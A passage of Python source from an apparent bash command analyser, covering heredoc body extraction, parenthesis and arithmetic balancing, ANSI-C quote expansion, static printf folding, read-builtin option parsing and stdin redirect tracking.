                word_start = False
            index += 2
            continue
        if char == "'" and not double:
            single = True
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == "#" and not double and word_start:
            end = value.find("\n", index)
            if end == -1:
                end = length
            parts.append(value[index:end])
            index = end
            continue
        if value.startswith("$((", index) or (
            not double and word_start and value.startswith("((", index)
        ):
            arithmetic_end = _arithmetic_end(value, index + (char == "$"))
            if arithmetic_end is not None:
                parts.append(value[index:arithmetic_end])
                index = arithmetic_end
                word_start = False
                continue
        if value.startswith("$(", index) or (
            not double and value.startswith(("<(", ">("), index)
        ):
            paren_end = _balanced_paren(value, index + 1)
            if paren_end is not None and syntax_only:
                parts.append(value[index:paren_end])
                index = paren_end
                word_start = False
                continue
            if paren_end is not None:
                inner = _strip_heredoc_bodies(
                    value[index + 2 : paren_end - 1], dirs, depth
                )
                parts.append(f"{value[index : index + 2]}{inner})")
                word_start = False
                index = paren_end
                continue
        if char == "`" and (backticks := _BACKTICK_BODY.match(value, index)):
            inner = _strip_heredoc_bodies(
                backticks.group(1), dirs, depth, syntax_only=syntax_only
            )
            parts.append(f"`{inner}`")
            word_start = False
            index = backticks.end()
            continue
        if char == "<" and not double and (redirect := _heredoc_redirect(value, index)):
            heredoc, end = redirect
            pending.append((heredoc, len(parts)))
            parts.append(value[index:end])
            word_start = False
            index = end
            continue
        if char == "\n" and not double:
            word_start = True
            if pending:
                header = header_prefix + value[header_start:index]
                body_at = index + 1
                bodies: list[str] = []
                residues: list[str] = []
                scripts: list[str] = []
                unclosed = False
                for heredoc, _ in pending:
                    found = heredoc.find_end(value, body_at)
                    if found is None:
                        # The delimiter never occurs. Bash keeps the remainder
                        # as this body, including every later line.
                        tail = value[body_at:]
                        if tail and not tail.endswith("\n"):
                            tail += "\n"
                        bodies.append(tail)
                        body_at = length
                        unclosed = True
                        break
                    bodies.append(value[body_at : found[0]])
                    body_at = found[1]
                if syntax_only:
                    parts.append("\n")
                    pending.clear()
                    index = body_at
                    continue
                known_bodies = earlier_bodies + [
                    heredoc.input_text(body)
                    if heredoc.literal or not any(char in body for char in "$`")
                    else None
                    for (heredoc, _), body in zip(pending, bodies, strict=False)
                ]
                if planning_dirs is None:
                    planning_dirs = (
                        _copy_dirs(dirs) if dirs is not None else _Dirs("", "", [])
                    )
                plan, continued = _shell_heredoc_plan(
                    header, known_bodies, len(earlier_bodies), planning_dirs, depth
                )
                for number, ((heredoc, part), body) in enumerate(
                    zip(pending, bodies, strict=False)
                ):
                    if dirs is not None:
                        known = known_bodies[len(earlier_bodies) + number]
                        replacement = (
                            heredoc.input_text(body)
                            if number in plan.replacements
                            else None
                        )
                        marker = f"\0literalheredoc{len(dirs.heredoc_literals)}\0"
                        while marker in value or marker in dirs.heredoc_literals:
                            marker = marker.removesuffix("\0") + "_\0"
                        dirs.heredoc_literals[marker] = _HeredocBody(
                            heredoc.delimiter, known, replacement
                        )
                        parts[part] = f"<< {marker}"
                    _queue_heredoc_body(
                        plan, number, body, heredoc, scripts, residues, dirs, depth
                    )
                if residues:
                    parts.append(" " + " ".join(residues))
                if scripts or (not unclosed and _text_follows_heredoc(value, body_at)):
                    parts.append("\n")
                parts.extend(scripts)
                if continued:
                    header_prefix = header + "\n"
                    earlier_bodies = known_bodies
                else:
                    header_prefix = ""
                    earlier_bodies = []
                pending.clear()
                if unclosed:
                    return "".join(parts)
                index = header_start = body_at
                continue
            parts.append("\n")
            index += 1
            continue
        parts.append(char)
        word_start = not double and char in _SHELL_WORD_BREAKS
        index += 1
    return "".join(parts)


def _static_printf_parts(
    body: str, *, allow_command: bool = False
) -> tuple[str, str] | None:
    """Printf text and fd-0 file redirects that must stay attached to it."""
    body = _strip_heredoc_bodies(body)
    saved: list[str] = []
    if any(char in _SHELL_PUNCTUATION + "`" for char in body):
        protected, literals = _protect_shell_literals(body, capture_substitutions=True)
        tokens = _lex_shell(protected) or []
        if any(
            token
            and all(char in _SHELL_PUNCTUATION for char in token)
            and not _is_redirect(token, literals)
            for token in tokens
        ):
            # Folding a printf must not erase commands in the same substitution.
            output = _static_printf_after_exports(body) if allow_command else None
            return None if output is None else (output, "")
        words = []
        fds = _PrintfFds()
        source_tokens = iter(tokens)
        for token in source_tokens:
            word = _restore_shell_word(token, literals)
            if not _is_redirect(token, literals):
                if any(_word_substitutions([token], literals)):
                    return None
                words.append(word)
                continue
            # An fd-0 file open has to be reattached or the read disappears
            # with the substitution. A process substitution is stdin data.
            target_token = next(source_tokens, None)
            if target_token is None:
                if not _printf_keeps_stdout(word, None):
                    return None
                continue
            process = _process_source(target_token, literals)
            if process is not None and str(word) in {"<", "<>"}:
                if not fds.apply(word, process, process=True):
                    return None
                saved.append(_process_stdin_suffix(word, process))
                continue
            if any(_word_substitutions([target_token], literals)):
                return None
            target = _restore_redirect_target(word, target_token, literals, None)
            if not fds.apply(word, target):
                return None
            if piece := _printf_stdin_suffix(word, target, target_token):
                saved.append(piece)
        if not fds.keeps_stdout():
            return None
    else:
        try:
            words = shlex.split(body, posix=True)
        except ValueError:
            return None
    result = _static_printf_words(words, allow_command=allow_command)
    if result is None and allow_command:
        result = _static_printf_after_exports(body)
        saved = []
    if result is None:
        return None
    return result, "".join(saved)


def _static_printf(body: str, *, allow_command: bool = False) -> str | None:
    folded = _static_printf_parts(body, allow_command=allow_command)
    return None if folded is None else folded[0]


def _static_printf_words(words: list[str], *, allow_command: bool) -> str | None:
    if allow_command:
        while words and _ASSIGN_PREFIX.match(words[0]):
            words = words[1:]
    # ``command`` and ``builtin`` select the shell printf even when the
    # absolute ``/bin/printf`` form is not being folded.
    if words[:1] in (["command"], ["builtin"]):
        executable = 0
        wrapper = ""
        while executable < len(words) and words[executable] in {"command", "builtin"}:
            wrapper = words[executable]
            executable += 1
            if wrapper == "command":
                while words[executable : executable + 1] == ["-p"]:
                    executable += 1
            if words[executable : executable + 1] == ["--"]:
                executable += 1
        if executable < len(words) and (
            words[executable] == "printf"
            or (
                allow_command
                and wrapper == "command"
                and words[executable].startswith("/")
            )
        ):
            words = words[executable:]
    if len(words) < 2 or posixpath.basename(words[0]) != "printf":
        return None
    if not allow_command and words[0] != "printf":
        return None
    return _apply_printf(
        _decode_printf_escapes(words[1]), words[2:], allow_plain_b=allow_command
    )


def _static_printf_after_exports(body: str) -> str | None:
    """Resolve a wrapped static printf after valid, semicolon-separated exports."""
    tokens, literals = _execution_tokens(body, group_braces=True)
    braces = {
        literal: token for token, literal in literals.items() if literal in {"{", "}"}
    }
    items, _index = _parse_list(_separate_control_tokens(tokens), 0, braces, literals)
    if len(items) < 2:
        return None

    commands: list[list[str]] = []
    for index, (separator, pipeline) in enumerate(items):
        if (
            pipeline.negated
            or len(pipeline.pieces) != 1
            or (index < len(items) - 1 and separator != ";")
        ):
            return None
        piece = pipeline.pieces[0]
        if piece.kind != "cmd":
            return None
        commands.append([_restore_shell_word(word, literals) for word in piece.words])

    for command in commands[:-1]:
        if not command or command[0] != "export":
            return None
        assignments = command[1:]
        if assignments[:1] == ["--"]:
            assignments = assignments[1:]
        if not assignments or any(
            _ASSIGN_WORD.fullmatch(word) is None for word in assignments
        ):
            return None
    return _static_printf_words(commands[-1], allow_command=True)


_CASE_IN_TEXT = r"(?P<gap>[ \t\r\n]+(?:#[^\n]*\n[ \t\r\n]*)*)in(?=$|[ \t\r\n();&|<>])"
_BACKTICK_CONTENT = r"(?:[^`\\]|\\[\s\S])*"
_BACKTICK_BODY = re.compile(rf"`({_BACKTICK_CONTENT})`")
_CASE_WORD_PART = (
    r"""(?:[^ \t\r\n$"'`\\();&|<>]|\\[\s\S]|'[^']*'|"(?:[^"\\]|\\.)*"|\$(?!\()|"""
    rf"`{_BACKTICK_CONTENT}`)"
)
_CASE_HEADER = re.compile(r"case[ \t]+" + _CASE_WORD_PART + "+" + _CASE_IN_TEXT)
_CASE_SUB_NEXT = _CASE_WORD_PART + r"*\$\("
_CASE_SUBJECT = re.compile(r"case[ \t]+" + _CASE_SUB_NEXT)
_CASE_SUB_CONTINUATION = re.compile(_CASE_SUB_NEXT)
_CASE_SUB_END = re.compile(_CASE_WORD_PART + "*" + _CASE_IN_TEXT)
_CASE_COMMENT = re.compile(r"#[^\n]*")
_CASE_END = re.compile(r"esac(?=$|[ \t\r\n);&|<>])")


def _arithmetic_end(value: str, index: int) -> int | None:
    """Find the closing pair of an arithmetic command or expansion."""
    depth = 0
    quote = ""
    index += 2
    while index < len(value):
        char = value[index]
        if char == "\\" and quote != "'":
            index += 2
            continue
        if quote == "'":
            if char == quote:
                quote = ""
        elif value.startswith("$(", index) and not value.startswith("$((", index):
            end = _balanced_paren(value, index + 1)
            if end is None:
                return None
            index = end
            continue
        elif char == "\x60" and (backticks := _BACKTICK_BODY.match(value, index)):
            index = backticks.end()
            continue
        elif quote:
            if char == quote:
                quote = ""
        elif char in "'\"":
            quote = char
        elif char == "(":
            depth += 1
        elif char == ")":
            if depth == 0:
                return index + 2 if value.startswith("))", index) else None
            depth -= 1
        index += 1
    return None


def _balanced_paren(
    value: str,
    index: int,
    *,
    comments: dict[int, int] | None = None,
    quote_changes: dict[int, bool] | None = None,
) -> int | None:
    """Index just past the ``)`` that closes a group starting at ``index``."""
    depth = 0
    single = False
    double = False
    quoted_substitutions: list[int] = []
    parameters: list[int] = []
    cases: list[tuple[int, bool]] = []
    case_subjects: list[int] = []
    heredocs: list[_Heredoc] = []
    word_start = True
    command_start = True
    while index < len(value):
        char = value[index]
        in_parameter = bool(parameters) and parameters[-1] == depth
        if single:
            single = char != "'"
            index += 1
            continue
        if char == "\\" and (
            not double or value[index + 1 : index + 2] in {'"', "\\", "$", "`", "\n"}
        ):
            if value[index + 1 : index + 2] != "\n":
                word_start = command_start = False
            index += 2
            continue
        if char == "'" and not double:
            single = True
            word_start = command_start = False
            index += 1
            continue
        if char == '"':
            double = not double
            word_start = command_start = False
            index += 1
            continue
        if char == "#" and not double and word_start and not in_parameter:
            end = value.find("\n", index)
            if end == -1:
                return None
            if comments is not None:
                comments[index] = end
            index = end
            continue
        if char == "`" and (backticks := _BACKTICK_BODY.match(value, index)):
            word_start = command_start = False
            index = backticks.end()
            continue
        if double:
            if value.startswith("$(", index):
                if quote_changes is not None:
                    quote_changes[index] = False
                depth += 1
                quoted_substitutions.append(depth)
                double = False
                word_start = command_start = True
                index += 2
            else:
                index += 1
            continue
        if value.startswith("${", index):
            parameters.append(depth)
            word_start = command_start = False
            index += 2
            continue
        if in_parameter:
            # Parentheses in the parameter word are literal unless they
            # introduce a nested command substitution.
            if char == "}":
                parameters.pop()
            elif value.startswith("$(", index):
                depth += 1
                word_start = command_start = True
                index += 2
                continue
            index += 1
            continue
        if value.startswith("((", index) and (
            arithmetic_end := _arithmetic_end(value, index)
        ):
            if depth == 0:
                return arithmetic_end
            index = arithmetic_end
            word_start = command_start = False
            continue
        if char == "<" and (redirect := _heredoc_redirect(value, index)):
            heredoc, index = redirect
            heredocs.append(heredoc)
            word_start = command_start = False
            continue
        if char == "\n" and heredocs:
            body_start = index + 1
            for heredoc in heredocs:
                found = heredoc.find_end(value, body_start)
                if found is None:
                    break
                body_start = found[1]
            else:
                index = body_start
                word_start = command_start = True
                heredocs.clear()
                continue
            heredocs.clear()
        if cases and cases[-1][0] == depth:
            _, in_pattern = cases[-1]
            if command_start and (case_end := _CASE_END.match(value, index)):
                cases.pop()
                index = case_end.end()
                word_start = command_start = False
                continue
            if not in_pattern and value.startswith((";;", ";&"), index):
                cases[-1] = (depth, True)
                word_start = command_start = True
                index += 3 if value.startswith(";;&", index) else 2
                continue
            if in_pattern and (char == ")" or (char == "(" and command_start)):
                # A case arm's closing parenthesis has an optional opener.
                cases[-1] = (depth, char == "(")
                word_start = True
                command_start = char == ")"
                index += 1
                continue
        header = _CASE_HEADER.match(value, index) if command_start else None
        if (
            header is None
            and command_start
            and (subject := _CASE_SUBJECT.match(value, index))
        ):
            # Balance the subject substitution before looking for the case's `in`.
            depth += 1
            case_subjects.append(depth)
            index = subject.end()
            word_start = command_start = True
            continue
        if char == ")" and case_subjects and case_subjects[-1] == depth:
            if continuation := _CASE_SUB_CONTINUATION.match(value, index + 1):
                index = continuation.end()
                word_start = command_start = True
                continue
            case_subjects.pop()
            header = _CASE_SUB_END.match(value, index + 1)
            if header is not None:
                depth -= 1
        if header is not None:
            if comments is not None:
                for comment in _CASE_COMMENT.finditer(
                    value, header.start("gap"), header.end("gap")
                ):
                    comments[comment.start()] = comment.end()
            cases.append((depth, True))
            index = header.end()
            word_start = command_start = True
            continue
        if char == "(":
            depth += 1
        elif char == ")":
            if quoted_substitutions and depth == quoted_substitutions[-1]:
                quoted_substitutions.pop()
                double = True
                if quote_changes is not None:
                    quote_changes[index] = True
            depth -= 1
            if depth == 0:
                return index + 1
        word_start = not double and char in _SHELL_WORD_BREAKS
        if char not in " \t\r":
            command_start = not double and char in "(\n;|&"
        index += 1
    return None


def _expand_ansi_c(value: str, *, strip_comments: bool = False) -> str:
    """Turn ``$'...'`` into a quoted literal bash would have produced."""
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    word_start = True
    substitution_end = 0
    substitution_comments: dict[int, int] = {}
    substitution_quotes: dict[int, bool] = {}
    while index < length:
        char = value[index]
        if index in substitution_comments:
            index = substitution_comments[index]
            continue
        double = substitution_quotes.get(index, double)
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and (
            not double or value[index + 1 : index + 2] in {'"', "\\", "$", "`", "\n"}
        ):
            parts.append(value[index : index + 2])
            if value[index + 1 : index + 2] != "\n":
                word_start = False
            index += 2
            continue
        if char == "'" and not double:
            single = True
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            word_start = False
            parts.append(char)
            index += 1
            continue
        if char == "#" and not double and word_start:
            end = value.find("\n", index)
            if end == -1:
                end = length
            if not strip_comments:
                parts.append(value[index:end])
            index = end
            continue
        if double and index >= substitution_end and value.startswith("$(", index):
            # A quoted substitution starts a new shell context. Remove its
            # comments before their quotes reach the later expansion passes.
            comments: dict[int, int] = {}
            quote_changes: dict[int, bool] = {}
            paren_end = _balanced_paren(
                value, index + 1, comments=comments, quote_changes=quote_changes
            )
            if paren_end is not None:
                substitution_end = paren_end
                substitution_comments = comments
                substitution_quotes = quote_changes
                substitution_quotes[paren_end - 1] = True
                double = False
        if char == "`" and (backticks := _BACKTICK_BODY.match(value, index)):
            parts.extend(("`", _expand_ansi_c(backticks[1], strip_comments=True), "`"))
            word_start = False
            index = backticks.end()
            continue
        if not double and value.startswith("$'", index):
            cursor = index + 2
            decoded: list[str] = []
            closed = False
            while cursor < length:
                if value[cursor] == "'":
                    closed = True
                    cursor += 1
                    break
                if value[cursor] == "\\":
                    char, cursor = _ansi_escape(value, cursor, ansi_c=True)
                    decoded.append(char)
                    continue
                decoded.append(value[cursor])
                cursor += 1
            if closed:
                # Bash discards the rest of this quoted segment after a NUL.
                literal = "".join(decoded).partition("\0")[0]
                parts.append(_quote_expansion(literal, double_quoted=False))
                word_start = False
                index = cursor
                continue
        parts.append(char)
        word_start = not double and char in _SHELL_WORD_BREAKS
        index += 1
    return "".join(parts)


@dataclass
class _InputSource:
    body: str | None
    replacement_script: str | None = None

    def consume(self, read: "_HeredocRead") -> bool | None:
        if self.replacement_script is not None:
            self.replacement_script, _ = read.consume(self.replacement_script)
        if self.body is None:
            return None
        self.body, ok = read.consume(self.body)
        return ok


# Strings name inherited descriptors, integers name here-documents in the header.
_InputRoutes = dict[str, int | str | _InputSource | None]
_STANDARD_DESCRIPTOR_PATHS = {"/dev/stdin": "0", "/dev/stdout": "1", "/dev/stderr": "2"}


def _descriptor_path(value: str) -> str | None:
    if value in _STANDARD_DESCRIPTOR_PATHS:
        return _STANDARD_DESCRIPTOR_PATHS[value]
    match = re.fullmatch(r"(?:/dev/fd/|/proc/self/fd/)([0-9]+)", value)
    return _fd_number(match[1]) if match else None


@dataclass
class _InputRedirects:
    """Evaluate a redirect chain before committing any descriptor changes."""

    routes: _InputRoutes
    destinations: set[str] = _field(default_factory=set)
    moves: set[str] = _field(default_factory=set)
    failed: bool = False
    replaces_stdin: bool = False

    def apply(self, operator: str, target: str, heredoc: int | None = None) -> None:
        if self.failed:
            return
        if isinstance(target, _AmbiguousTarget):
            # Bash opens nothing for it and the command does not run.
            self.failed = True
            return
        fd = _printf_redirect_fd(operator)
        self.destinations.add(fd)
        if fd == "0" and (
            operator in {"<", "<>"} or (operator in {"<&", ">&"} and target == "-")
        ):
            self.replaces_stdin = True
        if operator == "<<":
            self.routes[fd] = (
                _InputSource(target.body, target.replacement_script)
                if isinstance(target, _HeredocBody)
                else heredoc
            )
        elif operator == "<<<":
            self.routes[fd] = _InputSource(
                target + "\n" if not isinstance(target, _ShellExpansion) else None
            )
        elif operator in {"<&", ">&"} and target == "-":
            self.routes[fd] = None
        else:
            move = operator in {"<&", ">&"} and (
                target.move
                if isinstance(target, _DescriptorTarget)
                else target.endswith("-")
            )
            source = None
            if operator in {"<&", ">&"}:
                source = _fd_number(target[:-1] if move else target)
            elif operator in {"<", "<>"}:
                source = _descriptor_path(target)
            if source is not None:
                if len(source) > 10 or int(source) > 2**31 - 1:
                    self.failed = True
                    return
                route = self.routes.get(source, source)
                if route is None:
                    self.failed = True
                    return
                self.routes[fd] = route
                if move and source != fd:
                    self.routes[source] = None
                    # An earlier redirect to the source already saved its
                    # original route for restoration.
                    if source not in self.destinations:
                        self.moves.add(source)
            else:
                if (
                    operator in {"<&", ">&"}
                    and (operator == "<&" or fd != "1" or move)
                    and not (
                        target.unresolved
                        if isinstance(target, _DescriptorTarget)
                        else not _NON_LITERAL.isdisjoint(target)
                    )
                ):
                    self.failed = True
                    return
                body = None if operator in {"<", "<>"} and target != "/dev/null" else ""
                self.routes[fd] = _InputSource(body)
                if operator in {"&>", "&>>"} or (operator == ">&" and fd == "1"):
                    self.destinations.add("2")
                    self.routes["2"] = _InputSource("")


def _apply_heredoc_redirect(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    counter: list[int],
    redirects: _InputRedirects,
    known: _Assignments | None = None,
) -> int:
    """Record one redirect and return the index after its target."""
    operator = _restore_shell_word(tokens[index], literals)
    index += 1
    target = ""
    if index < len(tokens) and tokens[index] not in _WORD_STOP:
        token = tokens[index]
        target = _restore_redirect_target(operator, token, literals, known)
        index += 1
    redirects.apply(operator, target, counter[0])
    counter[0] += operator == "<<"
    return index


def _heredoc_redirect_suffix(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    counter: list[int],
    inherited: _InputRoutes | None = None,
    known: _Assignments | None = None,
) -> tuple[int, _InputRedirects]:
    """Redirects attached to the command that just closed."""
    redirects = _InputRedirects(dict(inherited or {}))
    while index < len(tokens) and _is_redirect(tokens[index], literals):
        index = _apply_heredoc_redirect(
            tokens, index, literals, counter, redirects, known=known
        )
    return index, redirects


@dataclass(frozen=True)
class _HeredocRead:
    delimiter: str | None
    raw: bool = False
    count: int | None = None
    check_only: bool = False
    assigns: bool = True
    invalid_subscript: bool = False

    def consume(self, body: str) -> tuple[str, bool]:
        if self.check_only:
            return body, self.assigns
        if self.delimiter is None and self.count is None:
            return "", True
        if self.count == 0:
            return body, self.assigns
        index = consumed = 0
        while index < len(body):
            char = body[index]
            index += 1
            if char == "\\" and not self.raw and index < len(body):
                char = body[index]
                index += 1
                if char == "\n":
                    continue
            elif char == self.delimiter:
                return body[index:], self.assigns
            elif char == "\0":
                continue
            consumed += 1
            if consumed == self.count:
                return body[index:], self.assigns
        return "", False


# Each action reads an enclosing descriptor. A missing read operation means
# the shell reads the remaining input as a script.
_HeredocAction = tuple[str, _HeredocRead | None, bool]


@dataclass
class _HeredocPlan:
    """Here-documents that become shell code, with preceding reads in order."""

    scripts: dict[int, tuple[_HeredocRead, ...]] = _field(default_factory=dict)
    functions: dict[int, str] = _field(default_factory=dict)
    bodies: dict[int, _InputSource] = _field(default_factory=dict)
    reads: dict[int, list[_HeredocRead]] = _field(default_factory=dict)
    replacements: set[int] = _field(default_factory=set)
    depth: int = 0


_READ_DESTINATION = re.compile(r"([A-Za-z_][A-Za-z0-9_]*)(?:\[(.+)\])?", re.DOTALL)


def _read_input(words: list[str], dirs: "_Dirs") -> tuple[str, _HeredocRead] | None:
    """Parse the shell builtin's input descriptor and consumption options."""
    fd = "0"
    delimiter: str | None = "\n"
    raw = False
    count: int | None = None
    exact_count = False
    check_only = False
    array: str | None = None
    destinations: list[str] = []
    args = iter(words)
    for word in args:
        if word == "--" or not word.startswith("-") or word == "-":
            destinations = list(args) if word == "--" else [word, *args]
            break
        for index, option in enumerate(word[1:], 2):
            if option == "r":
                raw = True
            elif option in "adinuNpt":
                value = word[index:] or next(args, None)
                if value is None:
                    return None
                if option == "a":
                    array = value
                elif option == "d":
                    delimiter = value[:1] or "\0"
                elif option == "u":
                    descriptor = _fd_number(value)
                    if descriptor is None:
                        return None
                    fd = descriptor
                elif option in "nN":
                    number = re.fullmatch(
                        r"([+-]?)0*([0-9]{1,10})", value.strip(" \t\n\r\v\f")
                    )
                    if number is None:
                        return None
                    count = int(number[1] + number[2])
                    if not 0 <= count <= 2**31 - 1:
                        return None
                    exact_count = option == "N"
                elif option == "t":
                    timeout_pattern = r"[+-]?(?:[0-9]+(?:\.[0-9]*)?|\.[0-9]+)"
                    if not re.fullmatch(timeout_pattern, value):
                        return None
                    check_only = not value.lstrip("+-").strip("0.")
                    if value.startswith("-") and not check_only:
                        return None
                break
            elif option not in "es":
                return None
    invalid_subscript = False
    if check_only:
        assigns = True
    elif array is not None:
        assigns = _VARIABLE_NAME.fullmatch(array) is not None and not dirs.is_readonly(
            array
        )
    else:
        matches = [
            _READ_DESTINATION.fullmatch(name) for name in destinations or ["REPLY"]
        ]
        if matches and matches[0] is None:
            return None
        assigns = all(matches)
        for match in matches:
            if match is None:
                break
            name, subscript = match.groups()
            assigns &= not dirs.is_readonly(name)
            if (
                subscript is None
                or name in dirs.associative_arrays
                or any(opener in subscript for opener in _SUBSTITUTION_OPENERS)
            ):
                continue
            try:
                if subscript.strip():
                    index = _eval_arith(subscript, dict(dirs.assignments))
                    assigns &= _indexed_array_index(name, index, dirs.assignments) >= 0
            except (ValueError, ZeroDivisionError, RecursionError):
                invalid_subscript = True
                break
    return fd, _HeredocRead(
        None if exact_count else delimiter,
        raw,
        count,
        check_only,
        assigns,
        invalid_subscript,
    )


_STDIN_READER_VALUES = {
    "cat": set(),
    "wc": {"--files0-from"},
    "sort": {
        "-k",
        "-o",
        "-S",
        "-t",
        "-T",
        "--buffer-size",
        "--compress-program",
        "--files0-from",
        "--key",
        "--output",
        "--parallel",
        "--random-source",
        "--separator",
        "--sort",
        "--temporary-directory",
    },
    "tee": set(),
}
_CAT_OPTIONS = frozenset(
    {
        "-A",
        "-b",
        "-e",
        "-E",
        "-n",
        "-s",
        "-t",
        "-T",
        "-u",
        "-v",
        "--number",
        "--number-nonblank",
        "--show-all",
        "--show-ends",
        "--show-nonprinting",
        "--show-tabs",
        "--squeeze-blank",
    }
)
_CAT_LONG_OPTIONS = tuple(
    option for option in _CAT_OPTIONS | _INFORMATION_OPTIONS if option.startswith("--")
)


def _cat_reads_with(option: str) -> bool:
    if option.startswith("--"):
        resolved = _gnu_long_option(option, _CAT_LONG_OPTIONS)
        return bool(resolved and not resolved[1] and resolved[0] in _CAT_OPTIONS)
    return option in _CAT_OPTIONS


def _stdin_consumers(words: list[str]) -> Iterator[str]:
    """Find descriptors drained by the supported external readers."""
    invoked, _, failed = _unwrap_invocation(words, _shell_builtin(words))
    if failed or not invoked:
        return
    program = posixpath.basename(invoked[0]).lower()
    values = _STDIN_READER_VALUES.get(program)
    if values is None:
        return
    args = list(command_arguments(invoked[1:], values))
    if any(
        option in _INFORMATION_OPTIONS
        or (
            program == "cat"
            and option
            and not _is_redirect(option, {})
            and not _cat_reads_with(option)
        )
        for option, _ in args
    ):
        return
    if program == "tee":
        yield "0"
        return
    files = [value for option, value in args if not option]
    source_lists = [value for option, value in args if option == "--files0-from"]
    if source_lists:
        files = source_lists
    for operand in files or ["-"]:
        descriptor = "0" if operand == "-" else _descriptor_path(operand)
        if descriptor is not None:
            yield descriptor


def _heredoc_effect(
    words: list[str],
    previous: bool,
    launch: "_Launch",
    descriptors: _InputRoutes,
    plan: _HeredocPlan,
) -> tuple[bool, bool]:
    """Status of one simple command, and whether it ends the list like exit."""
    dirs = launch.dirs
    builtin = _shell_builtin(words)
    if builtin[:1] == ["exit"]:
        arguments = [builtin[i] for i in _argument_indexes(builtin, {})][1:]
        return _operand_success(arguments, previous), True
    replacement = _exec_replaces_shell(builtin, dirs)
    invoked, directory, failed = _unwrap_invocation(words, builtin, launch)
    if failed:
        return launch.detached, replacement
    child_cwd = _resolve_path(directory, dirs.cwd) if directory else dirs.cwd
    invoked = [invoked[i] for i in _argument_indexes(invoked, {})]
    script_index = _shell_c_operand(invoked)
    if _is_shell(invoked):
        startup = _shell_startup(invoked)
        if not startup.runs:
            status = _shell_startup_status(
                invoked, startup, child_cwd, descriptors, plan.bodies
            )
            return launch.detached or status, replacement
    if script_index is not None and plan.depth < _NESTED_SHELL_DEPTH:
        child = _child_shell_dirs(dirs, invoked, child_cwd)
        child.pipes = []
        scope = _SCOPE.get()
        token = _SCOPE.set(
            replace(scope, files=dict(scope.files)) if scope is not None else None
        )
        try:
            status = _run_text(
                invoked[script_index],
                child,
                plan.depth + 1,
                [],
                bind=True,
                persist_dir=True,
            )
            return launch.detached or status, replacement
        finally:
            _SCOPE.reset(token)
    return launch.detached or _command_succeeds(invoked, builtin, dirs), replacement


def _absorb_heredoc(
    plan: _HeredocPlan,
    actions: list[_HeredocAction],
    descriptors: _InputRoutes,
    *,
    keep: bool,
    func_name: str | None = None,
) -> list[_HeredocAction]:
    """Apply descriptor redirects and record the body left for each shell."""
    if not keep:
        return []
    inherit: list[_HeredocAction] = []
    for fd, read, replacement in actions:
        target = descriptors.get(fd, fd)
        if isinstance(target, str):
            inherit.append((target, read, replacement))
        elif read is not None:
            if isinstance(target, int):
                plan.reads.setdefault(target, []).append(read)
                target = plan.bodies.get(target)
            if isinstance(target, _InputSource):
                target.consume(read)
        elif isinstance(target, int) and target not in plan.scripts:
            plan.scripts[target] = tuple(plan.reads.get(target, ()))
            if func_name:
                plan.functions[target] = func_name
            if replacement:
                plan.replacements.add(target)
    return inherit


def _read_status(
    read: _HeredocRead,
    route: int | str | _InputSource | None,
    bodies: dict[int, _InputSource] | None = None,
) -> bool | None:
    if route is None:
        return False
    if isinstance(route, int) and bodies is not None:
        route = bodies.get(route)
    if isinstance(route, _InputSource) and route.body is not None:
        return read.consume(route.body)[1]
    return None


def _keep_input_routes(
    dirs: "_Dirs", builtin: list[str], redirects: _InputRedirects, *, function: bool
) -> None:
    if (
        not redirects.failed
        and not function
        and builtin[:1] == ["exec"]
        and _peel_exec(builtin) == []
    ):
        dirs.input_fds = redirects.routes
    elif function or not builtin or builtin[0] in _BASH_BUILTINS:
        # Bash restores temporary redirect destinations even when a later
        # redirect fails. Sources already closed by a move stay closed.
        dirs.input_fds.update(dict.fromkeys(redirects.moves))


def _restore_group_routes(
    dirs: "_Dirs", inherited: _InputRoutes, redirects: _InputRedirects
) -> None:
    if not redirects.failed:
        for fd in redirects.destinations:
            if fd in inherited:
                dirs.input_fds[fd] = inherited[fd]
            else:
                dirs.input_fds.pop(fd, None)
    dirs.input_fds.update(dict.fromkeys(redirects.moves))


def _input_redirects(words: list[str], inherited: _InputRoutes) -> _InputRedirects:
    redirects = _InputRedirects(dict(inherited))
    for option, value in command_arguments(words, set()):
        if _is_redirect(option, {}):
            redirects.apply(option, value)
    return redirects


def _heredoc_simple(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    plan: _HeredocPlan,
    counter: list[int],
    closing: str | None,
    terminators: frozenset[str],
    previous: bool,
    dirs: "_Dirs",
    *,
    keep: bool,
) -> tuple[int, bool, list[_HeredocAction], bool]:
    """One simple command. Return status, stdin actions, and whether it exits."""
    start = index
    words: list[str] = []
    raw: list[str] = []
    redirects = _InputRedirects(dict(dirs.input_fds))
    while index < len(tokens):
        token = tokens[index]
        if (
            token in _WORD_STOP
            or token in terminators
            or (closing is not None and token == closing)
        ):
            break
        if _is_redirect(token, literals):
            index = _apply_heredoc_redirect(
                tokens,
                index,
                literals,
                counter,
                redirects,
                known=dirs.assignments,
            )
            continue
        array = _take_array_assignment(tokens, index, literals)
        if array is not None:
            token, index = array
        else:
            index += 1
        raw.append(token)
        word = _restore_command_word(
            token, literals, _expand_names(token, dirs.assignments)
        )
        if words or not _ASSIGN_PREFIX.match(word):
            words.append(word)
    if not keep:
        return index, True, [], False
    function = bool(words and words[0] in dirs.functions)
    builtin = _shell_builtin(words)
    if redirects.failed:
        _keep_input_routes(dirs, builtin, redirects, function=function)
        return index, False, [], False
    launch = _Launch(dirs, _prefix_assignments(raw, literals, dirs.assignments))
    if function:
        _keep_input_routes(dirs, builtin, redirects, function=True)
        ok = _run_user_function(
            words[0],
            dirs,
            plan.depth,
            [],
            call_redirects=redirects,
            arguments=_positional_words(words),
            environment=launch.environment,
        )
        return index, ok, [], False
    actions: list[_HeredocAction] = []
    status = None
    invalid_subscript = False
    if not words:
        scope = _SCOPE.get()
        scope_token = _SCOPE.set(
            replace(scope, files=dict(scope.files)) if scope is not None else None
        )
        try:
            status = (
                _run_substitutions(
                    tokens[start:index],
                    literals,
                    dirs,
                    plan.depth,
                    [],
                    commandless=True,
                )
                or redirects.replaces_stdin
            )
        finally:
            _SCOPE.reset(scope_token)
    elif (script_fd := _shell_script_fd(words, launch)) is not None:
